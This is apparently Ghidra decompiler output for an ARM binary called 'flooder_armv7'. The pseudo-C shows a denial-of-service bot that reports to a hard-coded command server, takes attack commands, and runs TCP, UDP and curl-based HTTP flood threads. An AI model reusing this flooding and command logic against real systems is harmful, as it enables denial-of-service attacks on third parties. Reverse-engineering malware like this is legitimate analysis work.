/*
 * Decompilato con Ghidra 11.4.3
 * Programma: flooder_armv7
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// Selezione automatica: 49 di 223 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- curl_multi_poll @ 0001100c ----

void curl_multi_poll(void)

{
  (*(code *)PTR_curl_multi_poll_00030020)();
  return;
}

// ---- curl_global_init @ 00011018 ----

void curl_global_init(void)

{
  (*(code *)PTR_curl_global_init_00030024)();
  return;
}

// ---- curl_slist_free_all @ 0001103c ----

void curl_slist_free_all(void)

{
  (*(code *)PTR_curl_slist_free_all_00030030)();
  return;
}

// ---- curl_multi_remove_handle @ 00011054 ----

void curl_multi_remove_handle(void)

{
  (*(code *)PTR_curl_multi_remove_handle_00030038)();
  return;
}

// ---- curl_global_cleanup @ 0001106c ----

void curl_global_cleanup(void)

{
  (*(code *)PTR_curl_global_cleanup_00030040)();
  return;
}

// ---- sendto @ 000110a8 ----
ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendto_00030054)(__fd);
  return sVar1;
}

// ---- curl_multi_perform @ 00011138 ----

void curl_multi_perform(void)

{
  (*(code *)PTR_curl_multi_perform_00030084)();
  return;
}

// ---- socket @ 000111a4 ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_socket_000300a8)(__domain);
  return iVar1;
}

// ---- curl_easy_setopt @ 000111b0 ----

void curl_easy_setopt(void)

{
  (*(code *)PTR_curl_easy_setopt_000300ac)();
  return;
}

// ---- curl_easy_cleanup @ 000111c8 ----

void curl_easy_cleanup(void)

{
  (*(code *)PTR_curl_easy_cleanup_000300b4)();
  return;
}

// ---- curl_slist_append @ 000111d4 ----

void curl_slist_append(void)

{
  (*(code *)PTR_curl_slist_append_000300b8)();
  return;
}

// ---- curl_easy_init @ 000111ec ----

void curl_easy_init(void)

{
  (*(code *)PTR_curl_easy_init_000300c0)();
  return;
}

// ---- connect @ 0001121c ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_000300d0)(__fd);
  return iVar1;
}

// ---- curl_multi_setopt @ 00011258 ----

void curl_multi_setopt(void)

{
  (*(code *)PTR_curl_multi_setopt_000300e4)();
  return;
}

// ---- curl_multi_init @ 00011264 ----

void curl_multi_init(void)

{
  (*(code *)PTR_curl_multi_init_000300e8)();
  return;
}

// ---- curl_multi_cleanup @ 00011270 ----

void curl_multi_cleanup(void)

{
  (*(code *)PTR_curl_multi_cleanup_000300ec)();
  return;
}

// ---- curl_multi_info_read @ 000112a0 ----

void curl_multi_info_read(void)

{
  (*(code *)PTR_curl_multi_info_read_000300fc)();
  return;
}

// ---- curl_multi_add_handle @ 000112dc ----

void curl_multi_add_handle(void)

{
  (*(code *)PTR_curl_multi_add_handle_00030110)();
  return;
}

// ---- __isoc23_strtol @ 00011330 ----

void __isoc23_strtol(void)

{
  (*(code *)PTR___isoc23_strtol_0003012c)();
  return;
}

// ---- main @ 00011340 ----

undefined4 main(void)

{
  uint uVar1;
  uint uVar2;
  __sighandler_t __handler;
  
  __handler = (__sighandler_t)(DAT_00011378 + 0x1134a);
  signal(2,__handler);
  signal(0xf,__handler);
  signal(0xd,(__sighandler_t)0x1);
  uVar1 = __time64(0);
  uVar2 = getpid();
  srand(uVar2 ^ uVar1);
  connect_loop();
  return 0;
}

// ---- deregister_tm_clones @ 000113d4 ----

void deregister_tm_clones(void)

{
  code *pcVar1;
  
  if ((DAT_000113f4 + 0x113e0 != DAT_000113f0 + 0x113de) &&
     (pcVar1 = *(code **)(DAT_000113f8 + 0x113e2 + DAT_000113fc), pcVar1 != (code *)0x0)) {
    (*pcVar1)();
    return;
  }
  return;
}

// ---- register_tm_clones @ 00011400 ----

void register_tm_clones(void)

{
  int iVar1;
  code *pcVar2;
  
  iVar1 = (DAT_00011428 + 0x1140c) - (DAT_00011424 + 0x11408);
  if (((iVar1 >> 2) - (iVar1 >> 0x1f) >> 1 != 0) &&
     (pcVar2 = *(code **)(DAT_0001142c + 0x11410 + DAT_00011430), pcVar2 != (code *)0x0)) {
    (*pcVar2)();
    return;
  }
  return;
}

// ---- connect_loop @ 000114d8 ----
void connect_loop(void)

{
  char cVar1;
  size_t sVar2;
  int iVar3;
  int iVar4;
  size_t __n;
  utsname *puVar5;
  char *pcVar6;
  int iVar7;
  utsname *puVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  size_t sVar14;
  char *pcVar15;
  int *piVar16;
  pthread_mutex_t *__mutex;
  char *__s2;
  char *__s2_00;
  void *local_3180;
  undefined4 local_317c;
  undefined4 local_3178;
  void *local_3174;
  void *local_3170;
  undefined4 local_316c;
  undefined1 auStack_3168 [32];
  undefined4 local_3148;
  undefined4 uStack_3144;
  char acStack_30c8 [160];
  undefined1 auStack_3028 [4096];
  utsname local_2028 [21];
  
  iVar9 = DAT_00011910 + 0x114ea;
  iVar3 = uname(local_2028);
  if (iVar3 == 0) {
    snprintf((char *)&local_3148,0x80,(char *)(DAT_00011914 + 0x1150c),local_2028[0].machine);
  }
  else {
    local_3148 = *(undefined4 *)(DAT_00011974 + 0x118ec);
    uStack_3144 = *(undefined4 *)(DAT_00011974 + 0x118f0);
  }
  iVar3 = DAT_0001191c;
  iVar10 = *(int *)(DAT_00011918 + 0x11518);
  do {
    if (iVar10 == 0) {
      return;
    }
    iVar10 = socket(2,1,0);
    if (iVar10 < 0) {
LAB_000118dc:
      sleep(5);
    }
    else {
      sVar14 = 0;
      local_2028[0].sysname[0] = '\x02';
      local_2028[0].sysname[1] = '\0';
      local_2028[0].sysname[2] = '\x16';
      local_2028[0].sysname[3] = '}';
      local_2028[0].sysname[4] = '\0';
      local_2028[0].sysname[5] = '\0';
      local_2028[0].sysname[6] = '\0';
      local_2028[0].sysname[7] = '\0';
      local_2028[0].sysname[8] = '\0';
      local_2028[0].sysname[9] = '\0';
      local_2028[0].sysname[10] = '\0';
      local_2028[0].sysname[0xb] = '\0';
      local_2028[0].sysname[0xc] = '\0';
      local_2028[0].sysname[0xd] = '\0';
      local_2028[0].sysname[0xe] = '\0';
      local_2028[0].sysname[0xf] = '\0';
      iVar4 = inet_pton(2,(char *)(DAT_00011920 + 71000),local_2028[0].sysname + 4);
      if ((iVar4 != 1) || (iVar4 = connect(iVar10,(sockaddr *)local_2028,0x10), iVar4 < 0)) {
        close(iVar10);
        goto LAB_000118dc;
      }
      iVar4 = snprintf(acStack_30c8,0xa0,(char *)(DAT_00011924 + 0x11586),&local_3148);
      send_all_fd(iVar10,acStack_30c8,iVar4);
      puts((char *)(DAT_00011928 + 0x1159a));
      fflush((FILE *)**(undefined4 **)(iVar9 + DAT_0001192c));
      if (*(int *)(DAT_00011930 + 0x115ae) != 0) {
        __s2 = (char *)(DAT_00011934 + 0x115be);
        do {
          __n = recv(iVar10,auStack_3028,0xfff,0);
          if ((int)__n < 1) break;
          auStack_3028[__n] = 0;
          puVar5 = local_2028;
          sVar2 = __n;
          if (__n + sVar14 < 0x2000) {
            puVar5 = (utsname *)(local_2028[0].sysname + sVar14);
            sVar2 = __n + sVar14;
          }
          memcpy(puVar5,auStack_3028,__n);
          local_2028[0].sysname[sVar2] = '\0';
          pcVar6 = strchr(local_2028[0].sysname,10);
          puVar5 = local_2028;
          if (pcVar6 != (char *)0x0) {
LAB_0001160c:
            *pcVar6 = '\0';
            if (puVar5->sysname[0] == '\t' || puVar5->sysname[0] == ' ') {
              do {
                puVar5 = (utsname *)(puVar5->sysname + 1);
              } while (puVar5->sysname[0] == '\t' || puVar5->sysname[0] == ' ');
            }
            sVar14 = strlen(puVar5->sysname);
            if (sVar14 != 0) {
              puVar8 = (utsname *)(puVar5->sysname + sVar14);
              do {
                puVar8 = (utsname *)(puVar8[0xffffffff].domainname + 0x40);
                sVar14 = sVar14 - 1;
                uVar11 = (byte)puVar8->sysname[0] - 10 & 0xff;
                if ((0x16 < uVar11) || (-1 < (int)((0x400009U >> uVar11) << 0x1f))) {
                  iVar4 = strcmp(puVar5->sysname,__s2);
                  if ((iVar4 != 0) &&
                     (iVar4 = strcmp(puVar5->sysname,(char *)(DAT_00011944 + 0x116c0)), iVar4 != 0))
                  {
                    pcVar15 = (char *)(DAT_00011948 + 0x116d0);
                    iVar7 = strncmp(puVar5->sysname,pcVar15,4);
                    iVar4 = DAT_00011958;
                    if (iVar7 != 0) {
                      pthread_mutex_lock((pthread_mutex_t *)(DAT_00011958 + 0x11762));
                      iVar7 = *(int *)(iVar4 + 0x1177a);
                      if (0 < iVar7) {
                        piVar13 = (int *)(iVar4 + 0x1177a);
                        iVar4 = 0;
                        piVar16 = piVar13 + iVar7;
                        goto LAB_00011784;
                      }
                      iVar4 = 0;
                      goto LAB_000117b6;
                    }
                    iVar4 = strncmp(puVar5->sysname,(char *)(DAT_0001194c + 0x116e2),8);
                    if ((iVar4 == 0) || (iVar4 = strcmp(puVar5->sysname,pcVar15), iVar4 == 0)) {
                      iVar4 = DAT_00011968;
                      pthread_mutex_lock((pthread_mutex_t *)(DAT_00011968 + 0x11872));
                      iVar7 = *(int *)(iVar4 + 0x1188a);
                      if (0 < iVar7) {
                        piVar13 = (int *)(iVar4 + 0x1188a);
                        piVar16 = piVar13 + iVar7;
                        do {
                          piVar13 = piVar13 + 1;
                          if (*piVar13 != 0) {
                            *(undefined4 *)(*piVar13 + 0x38) = 1;
                          }
                        } while (piVar16 != piVar13);
                      }
                      pthread_mutex_unlock((pthread_mutex_t *)(DAT_0001196c + 0x1189c));
                      *(undefined4 *)(DAT_00011970 + 0x118a6) = 0;
                    }
                    else {
                      pcVar15 = strchr(puVar5->sysname,0x20);
                      iVar4 = DAT_00011950;
                      if (pcVar15 != (char *)0x0) {
                        __s2_00 = pcVar15 + 1;
                        cVar1 = pcVar15[1];
                        while (cVar1 == ' ') {
                          __s2_00 = __s2_00 + 1;
                          cVar1 = *__s2_00;
                        }
                        pthread_mutex_lock((pthread_mutex_t *)(DAT_00011950 + 0x1171c));
                        iVar7 = *(int *)(iVar4 + 0x11734);
                        if (0 < iVar7) {
                          piVar13 = (int *)(iVar4 + 0x11734);
                          piVar16 = piVar13 + iVar7;
                          do {
                            piVar13 = piVar13 + 1;
                            iVar4 = *piVar13;
                            if (((iVar4 != 0) && (*(char **)(iVar4 + 0x2c) != (char *)0x0)) &&
                               (iVar7 = strcmp(*(char **)(iVar4 + 0x2c),__s2_00), iVar7 == 0)) {
                              *(undefined4 *)(iVar4 + 0x38) = 1;
                            }
                          } while (piVar16 != piVar13);
                        }
                        pthread_mutex_unlock((pthread_mutex_t *)(DAT_00011954 + 0x11758));
                      }
                    }
                  }
                  break;
                }
                puVar8->sysname[0] = 0;
              } while (sVar14 != 0);
            }
            goto LAB_00011650;
          }
LAB_0001165e:
          sVar14 = strlen(puVar5->sysname);
          memmove(local_2028,puVar5,sVar14);
          iVar4 = DAT_00011938;
          local_2028[0].sysname[sVar14] = (char)pcVar6;
        } while (*(int *)(iVar4 + 0x1167e) != 0);
      }
      close(iVar10);
      if (*(int *)(DAT_0001193c + 0x11690) != 0) goto LAB_000118dc;
    }
    iVar10 = *(int *)(DAT_00011940 + 0x1169c);
  } while( true );
LAB_00011784:
  do {
    piVar13 = piVar13 + 1;
    iVar12 = *piVar13;
    iVar7 = iVar4 * 4;
    if (iVar12 != 0) {
      if (*(int *)(iVar12 + 0x3c) != 0) {
        free(*(void **)(iVar12 + 0x20));
        free(*(void **)(*piVar13 + 0x2c));
        free(*(void **)(*piVar13 + 0x30));
        free((void *)*piVar13);
        if (piVar13 == piVar16) break;
        goto LAB_00011784;
      }
      iVar4 = iVar4 + 1;
      *(int *)(iVar3 + iVar7 + 0x1154a) = iVar12;
    }
  } while (piVar13 != piVar16);
LAB_000117b6:
  iVar7 = DAT_0001195c;
  __mutex = (pthread_mutex_t *)(DAT_0001195c + 0x117be);
  *(int *)(DAT_0001195c + 0x117d6) = iVar4;
  pthread_mutex_unlock(__mutex);
  local_3180 = (void *)0x0;
  local_317c = 0;
  local_3178 = 0;
  local_3174 = (void *)0x0;
  local_3170 = (void *)0x0;
  local_316c = 0;
  iVar4 = args_parse(puVar5,&local_3180,auStack_3168,0x20);
  if (iVar4 == 0) {
    pcVar15 = (char *)calloc(1,0x44);
    if (pcVar15 == (char *)0x0) {
      free(local_3170);
      free(local_3180);
      free(local_3174);
    }
    else {
      snprintf(pcVar15,0x20,(char *)(DAT_00011960 + 0x11808),auStack_3168);
      *(char **)(pcVar15 + 0x34) = pcVar15 + 0x38;
      pcVar15[0x38] = '\0';
      pcVar15[0x39] = '\0';
      pcVar15[0x3a] = '\0';
      pcVar15[0x3b] = '\0';
      pcVar15[0x3c] = '\0';
      pcVar15[0x3d] = '\0';
      pcVar15[0x3e] = '\0';
      pcVar15[0x3f] = '\0';
      *(void **)(pcVar15 + 0x20) = local_3180;
      *(undefined4 *)(pcVar15 + 0x28) = local_3178;
      *(undefined4 *)(pcVar15 + 0x24) = local_317c;
      *(void **)(pcVar15 + 0x30) = local_3170;
      *(void **)(pcVar15 + 0x2c) = local_3174;
      pthread_mutex_lock(__mutex);
      iVar4 = *(int *)(iVar7 + 0x117d6);
      if (iVar4 < 0x100) {
        *(int *)(iVar7 + 0x117d6) = iVar4 + 1;
        *(char **)((int)__mutex + iVar4 * 4 + 0x1c) = pcVar15;
        pthread_mutex_unlock(__mutex);
        pthread_create((pthread_t *)(pcVar15 + 0x40),(pthread_attr_t *)0x0,
                       (__start_routine *)(DAT_00011964 + 0x11860),pcVar15);
        pthread_detach(*(pthread_t *)(pcVar15 + 0x40));
      }
      else {
        free(local_3180);
        free(local_3174);
        free(local_3170);
        free(pcVar15);
        pthread_mutex_unlock(__mutex);
      }
    }
  }
LAB_00011650:
  puVar5 = (utsname *)(pcVar6 + 1);
  pcVar6 = strchr((char *)puVar5,10);
  if (pcVar6 == (char *)0x0) goto LAB_0001165e;
  goto LAB_0001160c;
}

// ---- udp_socket_to @ 00011b48 ----

int udp_socket_to(char *param_1,uint param_2,undefined2 *param_3)

{
  int __fd;
  int iVar1;
  hostent *phVar2;
  undefined4 local_1c [2];
  
  __fd = socket(2,2,0);
  if (-1 < __fd) {
    local_1c[0] = 0x80000;
    __setsockopt64(__fd,1,7,local_1c,4);
    param_3[1] = (ushort)((param_2 & 0xff) << 8) | (ushort)(param_2 >> 8) & 0xff;
    *(undefined4 *)(param_3 + 2) = 0;
    *(undefined4 *)(param_3 + 4) = 0;
    *(undefined4 *)(param_3 + 6) = 0;
    *param_3 = 2;
    iVar1 = inet_pton(2,param_1,param_3 + 2);
    if (iVar1 == 1) {
      return __fd;
    }
    phVar2 = gethostbyname(param_1);
    if (phVar2 != (hostent *)0x0) {
      *(undefined4 *)(param_3 + 2) = *(undefined4 *)*phVar2->h_addr_list;
      return __fd;
    }
    close(__fd);
  }
  return -1;
}

// ---- tcp_socket_to @ 00011bbc ----

int tcp_socket_to(char *param_1,uint param_2,int param_3)

{
  int __fd;
  int iVar1;
  hostent *phVar2;
  undefined4 local_3c;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  sockaddr local_28;
  
  __fd = socket(2,1,0);
  if (__fd < 0) {
    return -1;
  }
  local_28.sa_data._0_2_ = (ushort)((param_2 & 0xff) << 8) | (ushort)(param_2 >> 8) & 0xff;
  local_28.sa_family = 2;
  local_28.sa_data[2] = '\0';
  local_28.sa_data[3] = '\0';
  local_28.sa_data[4] = '\0';
  local_28.sa_data[5] = '\0';
  local_28.sa_data[6] = '\0';
  local_28.sa_data[7] = '\0';
  local_28.sa_data[8] = '\0';
  local_28.sa_data[9] = '\0';
  local_28.sa_data[10] = '\0';
  local_28.sa_data[0xb] = '\0';
  local_28.sa_data[0xc] = '\0';
  local_28.sa_data[0xd] = '\0';
  iVar1 = inet_pton(2,param_1,local_28.sa_data + 2);
  if (iVar1 != 1) {
    phVar2 = gethostbyname(param_1);
    if (phVar2 == (hostent *)0x0) goto LAB_00011c78;
    local_28.sa_data._2_4_ = *(undefined4 *)*phVar2->h_addr_list;
  }
  local_38 = param_3 / 1000;
  local_34 = local_38 >> 0x1f;
  local_30 = (param_3 % 1000) * 1000;
  local_2c = local_30 >> 0x1f;
  __setsockopt64(__fd,1,0x43,&local_38,0x10);
  __setsockopt64(__fd,1,0x42,&local_38,0x10);
  local_3c = 1;
  __setsockopt64(__fd,6,1,&local_3c,4);
  iVar1 = connect(__fd,&local_28,0x10);
  if (-1 < iVar1) {
    return __fd;
  }
LAB_00011c78:
  close(__fd);
  return -1;
}

// ---- method_udpkill @ 000122d0 ----

undefined4 method_udpkill(void *param_1)

{
  int iVar1;
  pthread_t *ppVar2;
  int iVar3;
  int iVar4;
  __start_routine *__start_routine;
  bool bVar5;
  pthread_t apStack_30 [4];
  
  ppVar2 = apStack_30;
  iVar1 = workers_for(4);
  if (0 < iVar1) {
    __start_routine = (__start_routine *)(DAT_00012320 + 0x122f0);
    iVar4 = 0;
    do {
      iVar3 = iVar4;
      iVar4 = iVar3 + 1;
      pthread_create(ppVar2,(pthread_attr_t *)0x0,__start_routine,param_1);
      ppVar2 = ppVar2 + 1;
    } while (iVar1 != iVar4);
    iVar1 = 0;
    ppVar2 = apStack_30;
    do {
      pthread_join(*ppVar2,(void **)0x0);
      bVar5 = iVar3 != iVar1;
      iVar1 = iVar1 + 1;
      ppVar2 = ppVar2 + 1;
    } while (bVar5);
  }
  return 0;
}

// ---- tcp_flood @ 00012530 ----
undefined4 tcp_flood(undefined4 *param_1)

{
  longlong lVar1;
  undefined8 uVar2;
  int iVar3;
  hostent *phVar4;
  uint uVar5;
  pthread_t pVar6;
  uint uVar7;
  void *pvVar8;
  int iVar9;
  ssize_t sVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  undefined1 *puVar14;
  undefined8 uVar15;
  uint local_658 [3];
  undefined4 local_64c;
  undefined8 local_648;
  undefined8 local_640;
  sockaddr local_638;
  undefined1 auStack_628 [127];
  undefined1 uStack_5a9;
  undefined1 local_5a8 [1404];
  
  lVar1 = now_ms();
  lVar1 = (longlong)(int)param_1[2] * 1000 + lVar1;
  uVar12 = (uint)lVar1;
  uVar11 = (uint)((ulonglong)lVar1 >> 0x20);
  local_638.sa_family = 2;
  local_638.sa_data._0_2_ =
       (ushort)((param_1[1] & 0xff) << 8) | (ushort)((uint)param_1[1] >> 8) & 0xff;
  local_638.sa_data[2] = '\0';
  local_638.sa_data[3] = '\0';
  local_638.sa_data[4] = '\0';
  local_638.sa_data[5] = '\0';
  local_638.sa_data[6] = '\0';
  local_638.sa_data[7] = '\0';
  local_638.sa_data[8] = '\0';
  local_638.sa_data[9] = '\0';
  local_638.sa_data[10] = '\0';
  local_638.sa_data[0xb] = '\0';
  local_638.sa_data[0xc] = '\0';
  local_638.sa_data[0xd] = '\0';
  iVar3 = inet_pton(2,(char *)*param_1,local_638.sa_data + 2);
  if (iVar3 != 1) {
    phVar4 = gethostbyname((char *)*param_1);
    if (phVar4 == (hostent *)0x0) {
      return 0;
    }
    local_638.sa_data._2_4_ = *(undefined4 *)*phVar4->h_addr_list;
  }
  uVar2 = DAT_00012708;
  uVar5 = __time64(0);
  pVar6 = pthread_self();
  local_658[0] = pVar6 ^ uVar5;
  uVar15 = now_ms();
  uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
  if (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11) {
    do {
      if (*(int *)param_1[5] != 0) {
        return 0;
      }
      iVar3 = 100;
      do {
        while( true ) {
          uVar15 = now_ms();
          uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
          if ((uVar11 < uVar5 || uVar5 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
             (iVar13 = *(int *)param_1[5], iVar13 != 0)) goto LAB_0001269a;
          uVar5 = socket(2,1,0);
          if ((int)uVar5 < 0) break;
          uVar7 = __fcntl_time64(uVar5,3,0);
          __fcntl_time64(uVar5,4,uVar7 | 0x800);
          local_658[1] = 1;
          __setsockopt64(uVar5,6,1,local_658 + 1,4);
          __setsockopt64(uVar5,6,0xc,local_658 + 1,4);
          connect(uVar5,&local_638,0x10);
          pvVar8 = memset(auStack_628,0,0x80);
          local_648 = uVar2;
          local_640 = uVar2;
          *(int *)((int)pvVar8 + ((int)uVar5 >> 5) * 4) = 1 << (uVar5 & 0x1f);
          iVar9 = __select64(uVar5 + 1,0,pvVar8,0,&local_648);
          if (0 < iVar9) {
            local_64c = 4;
            local_658[2] = iVar13;
            iVar13 = __getsockopt64(uVar5,1,4,local_658 + 2,&local_64c);
            if ((-1 < iVar13) && (local_658[2] == 0)) {
              puVar14 = &uStack_5a9;
              do {
                iVar13 = rand_r(local_658);
                puVar14 = puVar14 + 1;
                *puVar14 = (char)iVar13;
              } while (puVar14 != local_5a8 + 0x577);
              do {
                uVar15 = now_ms();
                uVar7 = (uint)((ulonglong)uVar15 >> 0x20);
                if ((uVar11 < uVar7 || uVar7 - uVar11 < (uint)(uVar12 <= (uint)uVar15)) ||
                   (*(int *)param_1[5] != 0)) break;
                sVar10 = send(uVar5,local_5a8,0x578,0x4000);
              } while (0 < sVar10);
            }
          }
          close(uVar5);
          iVar3 = iVar3 + -1;
          if (iVar3 == 0) goto LAB_0001269a;
        }
        iVar3 = iVar3 + -1;
      } while (iVar3 != 0);
LAB_0001269a:
      safe_pause_us(100);
      uVar15 = now_ms();
      uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
    } while (uVar5 <= uVar11 && (uint)(uVar12 <= (uint)uVar15) <= uVar5 - uVar11);
  }
  return 0;
}

// ---- method_flood @ 00013cd4 ----
undefined4 method_flood(int *param_1)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  pthread_t *__ptr;
  byte *__src;
  byte bVar5;
  byte bVar6;
  undefined4 *puVar7;
  int iVar8;
  int iVar9;
  byte *pbVar10;
  pthread_t *ppVar11;
  pthread_t *ppVar12;
  byte *pbVar13;
  void *__arg;
  char *__s;
  size_t sVar14;
  byte *pbVar15;
  __start_routine *__start_routine;
  undefined8 uVar16;
  rlimit64 local_30;
  
  iVar8 = DAT_0001400c;
  iVar2 = DAT_00014008;
  if (((param_1 == (int *)0x0) || (*param_1 == 0)) || (param_1[1] < 1)) {
    return 0xffffffff;
  }
  iVar9 = param_1[2];
  if (0 < iVar9) {
    puVar7 = (undefined4 *)(DAT_0001400c + 0x13d02);
    *(int *)(DAT_00014008 + 0x13d00) = param_1[1];
    *(int **)(iVar8 + 0x13d12) = param_1;
    *(int *)(iVar2 + 0x13d04) = iVar9;
    *(undefined4 *)(iVar2 + 0x13d08) = 2000;
    DataMemoryBarrier(0x1b);
    *puVar7 = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_00014122 + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_00014116 + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_0001411e + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    DataMemoryBarrier(0x1b);
    *(undefined4 *)(&UNK_0001411a + iVar8) = 0;
    DataMemoryBarrier(0x1b);
    pbVar10 = (byte *)*param_1;
    iVar2 = strncmp((char *)pbVar10,(char *)(DAT_00014010 + 0x13d52),8);
    if (iVar2 == 0) {
      pbVar10 = pbVar10 + 8;
      bVar1 = false;
    }
    else {
      bVar1 = false;
      iVar2 = strncmp((char *)pbVar10,(char *)(DAT_00014014 + 0x13d6a),7);
      if (iVar2 == 0) {
        pbVar10 = pbVar10 + 7;
        bVar1 = true;
      }
    }
    bVar5 = *pbVar10;
    pbVar13 = pbVar10;
    if (bVar5 != 0 && bVar5 != 0x2f) {
      do {
        if (((byte)(bVar5 - 0x23) < 0x1d) &&
           ((int)((0x10800001U >> (uint)(byte)(bVar5 - 0x23)) << 0x1f) < 0)) break;
        pbVar13 = pbVar13 + 1;
        bVar5 = *pbVar13;
      } while (bVar5 != 0 && bVar5 != 0x2f);
      sVar14 = (int)pbVar13 - (int)pbVar10;
      if (sVar14 - 1 < 0xff) {
        iVar2 = DAT_00014018 + sVar14;
        memcpy(&UNK_000141dc + DAT_00014018,pbVar10,sVar14);
        (&UNK_000141dc)[iVar2] = 0;
        if (*pbVar13 == 0x3a) {
          bVar5 = pbVar13[1];
          __src = pbVar13 + 1;
          bVar6 = bVar5 & 0xef;
          pbVar10 = __src;
          if (bVar6 != 0x2f && (bVar5 != 0 && bVar5 != 0x23)) {
            do {
              pbVar15 = pbVar10;
              pbVar10 = pbVar15 + 1;
              bVar5 = *pbVar10;
              bVar6 = bVar5 & 0xef;
            } while (bVar6 != 0x2f && (bVar5 != 0 && bVar5 != 0x23));
            if (__src < pbVar10) {
              sVar14 = (int)pbVar15 - (int)pbVar13;
              if (6 < (int)sVar14) {
                sVar14 = 7;
              }
              memcpy(&local_30,__src,sVar14);
              *(undefined1 *)((int)&local_30.rlim_cur + sVar14) = 0;
              iVar2 = __isoc23_strtol(&local_30,0,10);
              bVar6 = pbVar15[1] & 0xef;
              if (iVar2 - 1U < 0xffff) {
                *(int *)(DAT_00014044 + 0x13fb4) = iVar2;
              }
            }
          }
        }
        else {
          bVar6 = *pbVar13 & 0xef;
          pbVar10 = pbVar13;
        }
        if (bVar6 == 0x2f) {
          snprintf((char *)(DAT_00014048 + 0x13fd0),0x200,(char *)(DAT_0001404c + 0x13fc6),pbVar10);
        }
        iVar2 = DAT_0001401c;
        if (*(char *)(DAT_0001401c + 0x13dee) == '?') {
          __s = (char *)(DAT_0001401c + 0x13dee);
          sVar14 = strlen(__s);
          memmove((void *)(iVar2 + 0x13def),__s,sVar14 + 1);
          *(undefined1 *)(iVar2 + 0x13dee) = 0x2f;
        }
        iVar2 = DAT_00014024;
        if (bVar1) {
          iVar8 = DAT_00014020 + 0x13df4;
        }
        else {
          iVar8 = DAT_00014040 + 0x13f22;
        }
        snprintf((char *)(DAT_00014028 + 0x13e1a),0x400,(char *)(DAT_0001402c + 0x13e16),iVar8,
                 &UNK_0001422a + DAT_00014028,*(undefined4 *)(DAT_00014024 + 0x13dfe),
                 DAT_00014024 + 0x13e0a);
        local_30.rlim_cur._0_4_ = (*(int *)(iVar2 + 0x13e06) + 0x200) * 2;
        local_30.rlim_cur._4_4_ = (int)local_30.rlim_cur >> 0x1f;
        local_30.rlim_max._0_4_ = (int)local_30.rlim_cur;
        local_30.rlim_max._4_4_ = local_30.rlim_cur._4_4_;
        setrlimit64(RLIMIT_NOFILE,&local_30);
        uVar3 = __time64(0);
        uVar4 = getpid();
        srandom(uVar4 ^ uVar3);
        curl_global_init(3);
        __arg = *(void **)(iVar2 + 0x13e06);
        if ((int)__arg < 400) {
          sVar14 = 1;
        }
        else if ((int)__arg < 0xe10) {
          sVar14 = (int)__arg / 400;
          __arg = (void *)__divsi3(__arg,sVar14);
        }
        else {
          sVar14 = 8;
          __arg = (void *)((int)__arg >> 3);
        }
        if ((int)__arg < 1) {
          __arg = (void *)0x1;
        }
        uVar16 = __time64(0);
        iVar2 = DAT_00014034;
        uVar3 = *(uint *)(DAT_00014030 + 0x13e9a);
        *(uint *)(DAT_00014034 + 0x13eaa) = uVar3 + (uint)uVar16;
        *(uint *)(iVar2 + 0x13eae) =
             (int)((ulonglong)uVar16 >> 0x20) +
             ((int)uVar3 >> 0x1f) + (uint)CARRY4(uVar3,(uint)uVar16);
        __ptr = (pthread_t *)calloc(sVar14,4);
        if (__ptr != (pthread_t *)0x0) {
          __start_routine = (__start_routine *)(DAT_00014038 + 0x13ec2);
          ppVar12 = __ptr;
          do {
            ppVar11 = ppVar12 + 1;
            pthread_create(ppVar12,(pthread_attr_t *)0x0,__start_routine,__arg);
            ppVar12 = ppVar11;
          } while (ppVar11 != __ptr + sVar14);
          iVar2 = should_stop();
          while (iVar2 == 0) {
            sleep(1);
            iVar2 = should_stop();
          }
          ppVar12 = __ptr + -1;
          ppVar11 = ppVar12 + sVar14;
          do {
            ppVar12 = ppVar12 + 1;
            pthread_join(*ppVar12,(void **)0x0);
          } while (ppVar12 != ppVar11);
          free(__ptr);
          curl_global_cleanup();
          *(undefined4 *)(DAT_0001403c + 0x13f20) = 0;
          return 0;
        }
        curl_global_cleanup();
      }
    }
  }
  return 0xffffffff;
}

// ---- curl_multi_poll @ 00031014 ----
void curl_multi_poll(void)

{
                    /* curl_multi_poll@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_global_init @ 00031018 ----
void curl_global_init(void)

{
                    /* curl_global_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_slist_free_all @ 00031024 ----
void curl_slist_free_all(void)

{
                    /* curl_slist_free_all@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_remove_handle @ 0003102c ----
void curl_multi_remove_handle(void)

{
                    /* curl_multi_remove_handle@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_global_cleanup @ 00031034 ----
void curl_global_cleanup(void)

{
                    /* curl_global_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- sendto @ 00031048 ----
ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
                    /* sendto@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_multi_perform @ 00031078 ----
void curl_multi_perform(void)

{
                    /* curl_multi_perform@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- socket @ 0003109c ----
